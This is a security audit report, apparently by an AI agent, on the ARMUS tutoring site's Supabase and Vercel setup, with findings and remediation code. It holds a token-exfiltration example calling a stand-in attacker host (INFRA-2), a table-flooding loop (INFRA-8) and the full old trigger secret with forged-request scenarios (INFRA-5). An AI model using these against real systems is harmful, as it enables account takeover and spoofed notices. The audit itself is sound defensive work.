# INFRA audit: configuration, deployment surface, secrets

Scope: the working tree at /home/user/armus plus the full git history of every ref (762 commits on main, gh-pages, claude/stock-candidates and claude/english-master-site-design-xly3td). I read files and ran local greps only. I made no network calls and changed nothing in the repo.

## Findings

### INFRA-1: Signing out on the website leaves the browser subscribed to that account's push notifications
- Severity / confidence: Medium / high
- Where: auth.js:113-115; push-notifications.js:31-44 and 66-71; dashboard.html:5900-5936. The mobile app does this correctly in mobile/lib/auth.tsx:142-145.
  ```js
  // auth.js:113
  async function armusSignOut() {
    await armusSupabase.auth.signOut();
  }
  ```
  ```tsx
  // mobile/lib/auth.tsx:142 (the app does unregister)
  signOut: async () => {
    ...
    await unregisterPushNotifications();
    await supabase.auth.signOut();
  ```
- Problem: when a teacher turns on "Bildirimleri Aç" (dashboard.html:5923-5936), push-notifications.js:66 stores the browser's endpoint in push_subscriptions under that teacher's user_id. Sign-out (auth.js:113) never calls armusDisablePushNotifications, and the row and the browser subscription stay. send-push-notification (index.ts:251-262) keeps pushing to the endpoint. The service worker shows each push even when no ARMUS tab is open and nobody is signed in. Each push carries the sender's name and the first 120 characters of the message (index.ts:327-330), or the student's name and lesson time for a new booking. Two more effects:
  - armusGetPushSubscriptionStatus (push-notifications.js:31-44) only asks whether the browser has a subscription, not whether it belongs to the current user. The next person to sign in sees "Bildirimleri Kapat" as if notifications were theirs.
  - When that next person tries to subscribe, upsert(onConflict: "endpoint") hits the previous owner's row. The push_subscriptions_update_own policy rejects it, so the code unsubscribes and reports failure.
- Scenario: a teacher enables notifications on a family PC or a school/office computer, then signs out. For weeks, everyone using that browser profile sees system notifications like "Ayşe Y. sana mesaj gönderdi: <message text>" and "Yeni ders rezervasyonu: <student name> - <date> <time>". This lasts until the push service returns 410, which only happens if the browser's data is cleared.
- Fix:
  1. In auth.js, unsubscribe before the session ends, because RLS needs the session to delete the row:
     ```js
     async function armusSignOut() {
       try {
         const { data: { user } } = await armusSupabase.auth.getUser();
         if (user && typeof armusDisablePushNotifications === "function") {
           await armusDisablePushNotifications(user.id);
         } else if (navigator.serviceWorker) {
           const reg = await navigator.serviceWorker.getRegistration();
           const sub = reg && await reg.pushManager.getSubscription();
           if (sub) await sub.unsubscribe();
         }
       } catch (_e) {}
       await armusSupabase.auth.signOut();
     }
     ```
     Every page that offers sign-out must load push-notifications.js, or else the fallback branch above, which only unsubscribes the browser, must run.
  2. Register through a claim RPC, the same way register_expo_push_token works in migration_111.sql (having the endpoint means having the browser):
     ```sql
     create or replace function public.register_push_subscription(p_endpoint text, p_p256dh text, p_auth text)
     returns void language plpgsql security definer set search_path = public as $$
     begin
       if auth.uid() is null then raise exception 'not signed in'; end if;
       insert into push_subscriptions (user_id, endpoint, p256dh, auth)
       values (auth.uid(), p_endpoint, p_p256dh, p_auth)
       on conflict (endpoint) do update
         set user_id = excluded.user_id, p256dh = excluded.p256dh, auth = excluded.auth;
     end; $$;
     revoke all on function public.register_push_subscription(text,text,text) from public, anon;
     grant execute on function public.register_push_subscription(text,text,text) to authenticated;
     ```
     In armusGetPushSubscriptionStatus, report "subscribed" only if `armusSupabase.from("push_subscriptions").select("id").eq("endpoint", sub.endpoint)` returns a row. RLS limits that query to the user's own rows.

### INFRA-2: The Content-Security-Policy is only `frame-ancestors 'none'`: no script-src, connect-src or Permissions-Policy
- Severity / confidence: Medium / high
- Where: vercel.json:16-24
  ```json
  { "source": "/(.*)", "headers": [
      { "key": "X-Frame-Options", "value": "DENY" },
      { "key": "Content-Security-Policy", "value": "frame-ancestors 'none'" }, ...
  ```
- Problem: no page has a script-src, connect-src, img-src, object-src or base-uri restriction. There is no `<meta http-equiv>` CSP in any page either. supabase-config.js:4 creates the client with default storage, so the access token and refresh token sit in localStorage (`sb-rwdxubadjbwdsmrmgmkr-auth-token`). The pages build most of their UI with innerHTML from database content: admin.html 73 uses, dashboard.html 35, student-dashboard.html 25, my-lessons.html 24, mesajlar.html 17, teacher.html 14. Escaping is entirely manual through armusEscapeHtml (i18n.js:2507).
- Scenario: a teacher bio, review, message or support ticket that reaches a missed escape runs on whatever page renders it, including admin.html. Nothing stops `fetch("https://attacker/?t="+localStorage[...])` or loading a script from any host. The attacker gets the refresh token, which means a persistent takeover of that account. For an admin, that includes bans, refunds and payouts. A CSP would turn a missed escape into a blocked request.
- Fix: add the following to the "/(.*)" rule. Ship it as `Content-Security-Policy-Report-Only` first, then enforce. `'unsafe-inline'` is needed for now because the site has 144 inline `<script>` blocks and 56 inline `on*=` handlers. Even so, the policy blocks third-party script loads, plugin content, `<base>` hijacking and exfiltration through fetch/XHR and images. Later, move the inline scripts into files and drop `'unsafe-inline'`.
  ```
  default-src 'self'; script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net https://meet.jit.si;
  style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com;
  img-src 'self' data: blob: https://rwdxubadjbwdsmrmgmkr.supabase.co;
  media-src 'self' blob: https://rwdxubadjbwdsmrmgmkr.supabase.co;
  connect-src 'self' https://rwdxubadjbwdsmrmgmkr.supabase.co wss://rwdxubadjbwdsmrmgmkr.supabase.co;
  frame-src https://meet.jit.si; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'
  ```
  Also add `Permissions-Policy: camera=(self "https://meet.jit.si"), microphone=(self "https://meet.jit.si"), display-capture=(self "https://meet.jit.si"), geolocation=(), payment=(), usb=()`. The iyzico checkout is a top-level redirect (booking.html:1196 and 1706), so the CSP does not need to allow it.

### INFRA-3: Third-party scripts load with no Subresource Integrity, and Jitsi's script is not pinned to a version
- Severity / confidence: Low / high
- Where:
  - class.html:535 `<script src="https://meet.jit.si/external_api.js"></script>`, used at class.html:695.
  - 31 pages, admin.html:3077 among them: `<script src="https://cdn.jsdelivr.net/npm/@supabase/supabase-js@2.112.3/dist/umd/supabase.min.js"></script>` with no `integrity=`. No site page uses SRI anywhere; the only `integrity=` in the tree is inside mobile/node_modules.
- Problem: both scripts run in the armus.com.tr origin, where they can read the session tokens in localStorage. external_api.js is a mutable file served by meet.jit.si. It carries no version and cannot take an SRI hash, so whatever that host serves runs in the live lesson page of every student and teacher. supabase-js is pinned to an exact version, but without SRI a jsDelivr compromise or injection would run on every page, admin.html included.
- Scenario: a compromised or rogue response from meet.jit.si or jsDelivr exfiltrates the Supabase refresh token of every user who opens a lesson, or of an admin who opens the panel.
- Fix:
  - supabase-js: either self-host it (copy the 2.112.3 file to /vendor/supabase-js-2.112.3.min.js), or add `integrity="sha384-<openssl dgst -sha384 -binary supabase.min.js | openssl base64 -A>" crossorigin="anonymous"` to all 31 tags.
  - Jitsi: drop external_api.js and embed the room as a plain cross-origin iframe, as the app already does in mobile/app/class/[id].tsx:65-75. Use `<iframe src="https://meet.jit.si/<room>#config.prejoinConfig.enabled=false&..." allow="camera; microphone; display-capture; autoplay; clipboard-write">`. Jitsi's code then runs only in its own origin. Hang-up detection that currently uses readyToClose would need a postMessage listener or a "Dersten ayrıl" button.
  - Something to verify, not established from code: meet.jit.si's public service has restricted third-party iframe embedding since 2023 (embedded meetings limited to a few minutes, "demo use only"). If that still applies, web lessons embedded at class.html:695 would be cut off mid-lesson, and JaaS or a self-hosted Jitsi is needed.

### INFRA-4: Vercel publishes the whole repository, internal files included
- Severity / confidence: Low / high
- Where: vercel.json has no `outputDirectory`, rewrites or deny rules. There is no `.vercelignore`. The root package.json has no build script (only `"test": "node --test"`), and README.md says "no build step". Vercel therefore serves every tracked file at its path. Only its built-in ignore list (.git, node_modules, .gitignore, .env.local, ...) is excluded.
- Problem: these files can be downloaded from the production domain:
  - https://armus.com.tr/supabase/schema.sql, the full schema: every RLS policy, every SECURITY DEFINER function body, and the cron and trigger wiring.
  - /supabase/migration_N.sql, all 132 files. The comments describe past vulnerabilities and how they were exploited (for example migration_124.sql:3-58). migration_65.sql:31/48/65, 66:35, 94:25, 98:70/94/99, 104:504, 106:91, 108:113, 109:94, 110:276/386 and 112:76 contain the old x-armus-trigger-secret value `053fe0b4…ec34` (see INFRA-5).
  - /supabase/functions/<name>/index.ts, the source of all 22 edge functions, including the IP rate-limit logic (site-chat, send-contact-email) and the iyzico callback flow.
  - /mobile/**: app source, app.json (EAS projectId a98f1a60-…, owner "xodeshes-team"), eas.json, package-lock.json (exact dependency versions), CLAUDE.md, AGENTS.md, .claude/settings.json and .npmrc. Vercel only drops dotfiles on its own ignore list.
  - /tests/**, /PROJECT_SUMMARY.md (business plan: commission tiers and the trial-fee retention strategy), /README.md, /package.json, /fonts/build.py.
  - /level-test-bank/*.js is intentionally public: seviye-testi.html:892-896 loads it and the test is scored in the browser.

  migration_124.sql:9-10 says the GitHub repository is public, so this adds little that is new today. But the files stay downloadable from armus.com.tr even if the repository is made private, and the production domain itself hands out the old trigger secret and the full policy source.
- Scenario: anyone can run `curl https://armus.com.tr/supabase/schema.sql` or fetch /supabase/functions/payment-callback/index.ts to map every RLS gap and every edge-function check without touching GitHub.
- Fix: add /home/user/armus/.vercelignore:
  ```
  supabase/
  tests/
  mobile/
  PROJECT_SUMMARY.md
  README.md
  package.json
  fonts/build.py
  .claude/
  ```
  No page references these paths, which I checked with a grep of `*.html` and `*.js` outside mobile/. As a second layer, or if Vercel project settings override this, add `{ "source": "/(supabase|tests|mobile)/(.*)", "destination": "/404" }` to `rewrites` in vercel.json.

### INFRA-5: The old trigger secret is still in the tree, and nothing stops it being reused
- Severity / confidence: Low / medium. Exploitable only if the rotation in migration_124 was not fully done; I cannot see the live state.
- Where: the literal `053fe0b45c511da9f45e22f09f345d0e2ff74f84eada181a632ddb0737f0ec34` appears in 10 current migration files (see INFRA-4), 65 times across git history, and in 11 files on origin/claude/stock-candidates. The guard is migration_124.sql:64-73:
  ```sql
  if not exists (select 1 from vault.decrypted_secrets
    where name = 'armus_trigger_secret' and coalesce(decrypted_secret, '') <> '') then
    raise exception 'Store the new trigger secret first ...
  ```
- Problem: the guard only checks that some vault secret exists. It does not check that the value differs from the public one. The edge-function side (`TRIGGER_SECRET` env, step c at migration_124.sql:24-27) is a manual dashboard step that nothing verifies. If the operator stored the old value in Vault, or updated Vault but left the edge functions on the old value, the published secret still works. Updating only one side would break trigger calls with 401s, which is visible, so the realistic leftover risk is reuse.
- Scenario: with the old value, anyone can POST to policy-notices `{type:"student_banned", student_id}` (index.ts:259), send-message-notification, send-push-notification, notify-lessons-cancelled or payment-callback's reconcile path (index.ts:602-603), and the request is accepted as coming from the database. That lets them send official ARMUS "account closed" emails or push spam to any user.
- Fix: run this once in the SQL editor. It should return `false`. Also confirm in Dashboard → Edge Functions → Secrets that TRIGGER_SECRET's digest changed when migration_124 ran.
  ```sql
  select decrypted_secret = '053fe0b45c511da9f45e22f09f345d0e2ff74f84eada181a632ddb0737f0ec34' as still_burnt
  from vault.decrypted_secrets where name = 'armus_trigger_secret';
  ```
  Make this permanent by adding to the migration_124 guard (or a new migration_142): `if exists (select 1 from vault.decrypted_secrets where name='armus_trigger_secret' and decrypted_secret = '053fe0b4…ec34') then raise exception 'reused burnt trigger secret'; end if;`. Have every edge function reject the value too: `if (TRIGGER_SECRET.startsWith("053fe0b45c51")) throw new Error("burnt TRIGGER_SECRET")`. Once those checks are in, redact the literal from the old migration files.

### INFRA-6: push_subscriptions.endpoint accepts any URL with no per-user limit, so the push function POSTs anywhere, any number of times
- Severity / confidence: Low / high
- Where: schema.sql:3950-3969 (the same definition as migration_98.sql)
  ```sql
  endpoint text not null unique,  ...
  create policy "push_subscriptions_insert_own" on push_subscriptions for insert
    with check (auth.uid() = user_id);
  ```
  send-push-notification/index.ts:180 `return await fetch(subscription.endpoint, { method: "POST", ...` inside `Promise.all(subscriptions.map(...))` (index.ts:259), with no timeout.
- Problem: any signed-in user can insert rows directly over REST with `endpoint` set to any URL (http included) and as many rows as they like. Each notification for that user makes the edge function POST to every one of those URLs at once, with no timeout. sendBrowserPush handles notices one after another (index.ts:251-256).
- Scenario: a student inserts 5,000 rows pointing at a slow "tarpit" host they control, or at arbitrary third-party URLs. Each lesson_reminder push for their booking makes ARMUS's edge function fire 5,000 POSTs, which is request amplification from ARMUS's infrastructure. The student's notice is processed first, so the function hangs until its wall-clock limit. The teacher's browser reminder in the same call is never sent; the Expo phone push runs in parallel and still goes out. Message pushes, triggered whenever a teacher replies, do the same.
- Fix:
  ```sql
  alter table push_subscriptions add constraint push_subscriptions_endpoint_https
    check (endpoint ~ '^https://(fcm\.googleapis\.com|updates\.push\.services\.mozilla\.com|web\.push\.apple\.com|[a-z0-9.-]+\.notify\.windows\.com)/');
  create or replace function public.push_subscriptions_cap() returns trigger language plpgsql
  security definer set search_path = public as $$
  begin
    if (select count(*) from push_subscriptions where user_id = new.user_id) >= 10 then
      raise exception 'too_many_push_subscriptions';
    end if;
    return new;
  end; $$;
  create trigger push_subscriptions_cap before insert on push_subscriptions
    for each row execute procedure public.push_subscriptions_cap();
  ```
  In sendWebPush, add `signal: AbortSignal.timeout(10_000)` and skip endpoints that fail the same host check.

### INFRA-7: Clicking a notification navigates whichever ARMUS tab was focused last, which can end a live lesson, and does nothing in uncontrolled tabs
- Severity / confidence: Low / high
- Where: sw.js:28-35
  ```js
  self.clients.matchAll({ type: "window", includeUncontrolled: true }).then(clientsArr => {
    for (const client of clientsArr) {
      if (client.url.startsWith(self.location.origin) && "focus" in client) {
        client.navigate(url);
        return client.focus();
  ```
- Problem: matchAll returns window clients most-recently-focused first. The code navigates the first ARMUS tab, whatever it is: class.html with a running Jitsi call, or booking.html during checkout. `client.navigate()` also rejects for a client this worker doesn't control, and the code doesn't await the promise. The worker never calls clients.claim(), so the dashboard tab where notifications were just enabled is uncontrolled until a reload. Clicking there only focuses the tab, with no navigation and no error.
- Scenario: a teacher is in a lesson at class.html. A new-message push arrives from another student, and the teacher clicks it. The lesson tab navigates to /mesajlar.html, the Jitsi iframe is destroyed, and the call drops.
- Fix:
  ```js
  const target = new URL(url, self.location.origin);
  if (target.origin !== self.location.origin) return; // also hardens against any future payload URL
  event.waitUntil((async () => {
    const all = await self.clients.matchAll({ type: "window", includeUncontrolled: true });
    const same = all.find(c => c.url.split("#")[0] === target.href);
    if (same) return same.focus();
    return self.clients.openWindow(target.href);
  })());
  ```
  Add `self.addEventListener("activate", e => e.waitUntil(self.clients.claim()));`.

### INFRA-8: The public status page reveals booking volume, and anonymous visitors can turn its error indicator red
- Severity / confidence: Low / high
- Where:
  - supabase/functions/system-status/index.ts:43-57: public, no JWT check, returns `bookings_last_24h` and `errors_last_hour`.
  - status.html:161-180: shows "son 24 saatte N rezervasyon" and flags degraded when errors > 20.
  - The client_errors insert policy (schema.sql:2211-2216, migration_76.sql; nothing later changes it):
    ```sql
    with check ((user_id is null or user_id = auth.uid())
      and public.client_errors_recent_count(message, page_url) < 20)
    ```
- Problem: the throttle only counts rows with the same (message, page_url) pair. Varying the message gets past it, so migration_76's goal of stopping an anonymous caller from flooding the table is not met.
- Scenario:
  - Anyone can run `for i in 1..N: POST /rest/v1/client_errors {"message":"x"+i}` with the public publishable key. They get unlimited rows in the admin "Hata Günlüğü", and for the next hour the public /status page shows "Yüksek: Bir şeylerde sorun olabilir".
  - Separately, a competitor can poll system-status to track ARMUS's exact daily booking count.
- Fix: add a global cap.
  ```sql
  create or replace function public.client_errors_recent_total() returns integer
  language sql security definer stable set search_path = public as $$
    select count(*)::int from client_errors where created_at > now() - interval '1 minute' $$;
  grant execute on function public.client_errors_recent_total() to anon, authenticated;
  drop policy if exists "client_errors_insert_anyone" on client_errors;
  create policy "client_errors_insert_anyone" on client_errors for insert with check (
    (user_id is null or user_id = auth.uid())
    and public.client_errors_recent_count(message, page_url) < 20
    and public.client_errors_recent_total() < 60);
  ```
  In system-status, return `checkout_ok: count > 0` instead of the exact count. Base the error signal on `count(distinct message)`, or drop it from the public page.

### INFRA-9: 404.html uses relative URLs, so a 404 on any nested path renders broken
- Severity / confidence: Low / high (functional bug)
- Where: 404.html:22 `href="theme.css?v=18"`, :199 `src="logo-black.png"`, :202 `href="sss"`, :215 `href="teachers"`, :219 `src="i18n.js?v=57"`. There is no `<base>`.
- Problem: Vercel serves 404.html at the requested URL. For /blog/some-old-slug or /teacher/x, the browser requests /blog/theme.css and /blog/i18n.js, which are themselves 404s returned as text/html. `X-Content-Type-Options: nosniff` (vercel.json:21) blocks both. The page loses all 21 `var(--armus-…)` theme tokens, the logo is broken, the EN/TR toggle does nothing, and "Öğretmenleri Gör" / "Yardım" lead to /blog/teachers and /blog/sss, which are more 404s.
- Scenario: a visitor follows a stale search result for a renamed blog article, sees an unstyled, broken page and has no working link back.
- Fix: make every reference root-absolute: `/theme.css?v=18`, `/logo-black.png`, `/sss`, `/teachers`, `/i18n.js?v=57`, `/favicon…`, `/site.webmanifest?v=2`. Alternatively, add `<base href="/">` right after `<head>`.

### INFRA-10: Stale branches still hold old full copies of the site (gh-pages connects to the live Supabase project)
- Severity / confidence: Low / medium. I cannot see whether GitHub Pages or Vercel preview deployments are enabled.
- Where: origin/gh-pages (f186308, 2026-09-05) contains the September-era site: admin.html, booking.html, wallet.html, an old schema.sql and old edge functions. Its supabase-config.js points at the live project `rwdxubadjbwdsmrmgmkr` with the live publishable key. origin/claude/stock-candidates (2026-11-08) contains vercel.json plus 11 files with the old trigger secret.
- Problem: a branch named gh-pages in a public repository is normally published by GitHub Pages at `<owner>.github.io/<repo>/`. Anyone landing there gets a months-old ARMUS that logs into real accounts and books against the live database, on an origin the team doesn't watch. It has none of the client-side fixes since September, and its wallet top-up page calls create-wallet-topup, which no longer exists. If Vercel preview deployments are on, the claude/* branches also have live preview URLs.
- Scenario: a search engine indexes the github.io copy. Users sign in there with their real password, and support gets reports of features that "don't work".
- Fix: `git push origin --delete gh-pages claude/stock-candidates claude/english-master-site-design-xly3td`, after checking nothing needs them. Also confirm Settings → Pages is disabled.

## Checks with nothing found
- No service-role key, `sb_secret_…` key or JWT (`eyJ…`) in the tree or in any commit on any ref. The only keys are the two publishable keys: the current `sb_publishable_JpGf…` and the old `sb_publishable_60pe…` for the abandoned project zmdvaxsakxmkjeyukier. Both are public by design.
- No Resend (`re_…`), iyzico (`sandbox-…` or apiKey/secretKey literals), Stripe, AWS, Google (`AIza…`), GitHub (`ghp_`/`github_pat_`) or Slack tokens, PEM private keys, Postgres connection strings, `.env`, keystore or credential files anywhere in history. Every edge-function secret is read from `Deno.env`.
- VAPID: only the public key is committed (push-notifications.js:10). The private key comes from env (send-push-notification/index.ts:49). No base64url private-key-shaped strings appear in history.
- Expo: EXPO_ACCESS_TOKEN comes only from env. mobile/app.json and mobile/eas.json hold only projectId, owner and bundle ids. mobile/.gitignore excludes *.p8/*.p12/*.jks/*.key/.env*.local.
- No hard-coded passwords. The only email addresses in the site code are the support contacts. tests/fixtures holds only a timezone fixture.
- Trigger secret in the live definitions: every trigger and cron call uses `public.armus_trigger_headers()` (11 call sites in schema.sql, plus migration_137). Its execute permission is revoked from public, anon and authenticated (migration_124.sql:98), and no later migration re-grants it. Every trigger-called function rejects an empty TRIGGER_SECRET (`if (!TRIGGER_SECRET || …)`).
- robots.txt, sitemap.xml and site.webmanifest: the sitemap lists only public marketing and blog pages. robots.txt names panel paths, but those pages are public shells with RLS-gated data. The manifest is benign.
- Mixed content: every external reference on the site is https.
- Cache headers: the HTML is static and user data is fetched client-side from Supabase, so no shared cache can hold user data. sw.js and other JS get `max-age=0, must-revalidate`. calendar-feed answers `Cache-Control: no-store`.
- Referrer-Policy `strict-origin-when-cross-origin`: URLs carrying ids (class.html?booking=…) send only the origin to jit.si, fonts and jsDelivr.
- X-Frame-Options DENY, frame-ancestors 'none', nosniff and HSTS (preload) apply to every path through `/(.*)`.
- Dependencies: the root package.json has no dependencies. I checked the mobile lockfile against the advisories I know of: ws 8.23.0/7.5.13, send 0.19.2, serve-static 1.16.3, xml2js 0.6.0, @babel/traverse 7.29.14, node-forge 1.4.3, jpeg-js 0.4.4, nanoid 3.3.20, on-headers 1.1.0, cross-spawn 7.0.6, braces 3.0.3, micromatch 4.0.8, @xmldom/xmldom 0.8.15/0.9.12, ua-parser-js 0.7.41, shell-quote 1.10.0, react-native-webview 14.0.1, supabase-js 2.115.0. All are at or past the fixed versions, and the installed node_modules match the lock. I could not run npm audit offline.
- The CDN supabase-js is pinned to the exact version 2.112.3 on all 31 pages; there are no floating tags. The SRI gap is in INFRA-3.
- Push payload URLs are built on the server from SITE_URL (send-push-notification/index.ts:302, 330, 343, 375), and only the holder of the VAPID private key can push to a subscription. A push payload cannot cause an open redirect today; INFRA-7 adds a same-origin check anyway.
- sw.js has no fetch handler and caches nothing, so its "/" scope carries no stale-cache or response-tampering risk.
- VAPID public-key handling: the client key is hard-coded, subscribe errors are caught, and the server signs with env keys.
- expo_push_tokens: rows can only be written through register_expo_push_token, which validates the token format. The app unregisters on sign-out.
- iyzico checkout is a top-level redirect to paymentPageUrl, so no iyzico script runs on the armus.com.tr origin.
- Edge functions answer CORS `*`, but auth is a bearer header rather than cookies, so there is no CSRF exposure.
- Notes on configuration I could not see from the code:
  - IYZICO_BASE_URL defaults to the sandbox in create-payment, payment-callback and package-credits. Confirm production sets it.
  - Migrations 118-120, 125-128, 130 and 131 are not in the repo or its history, although the brief says 130 and 131 exist unapplied.
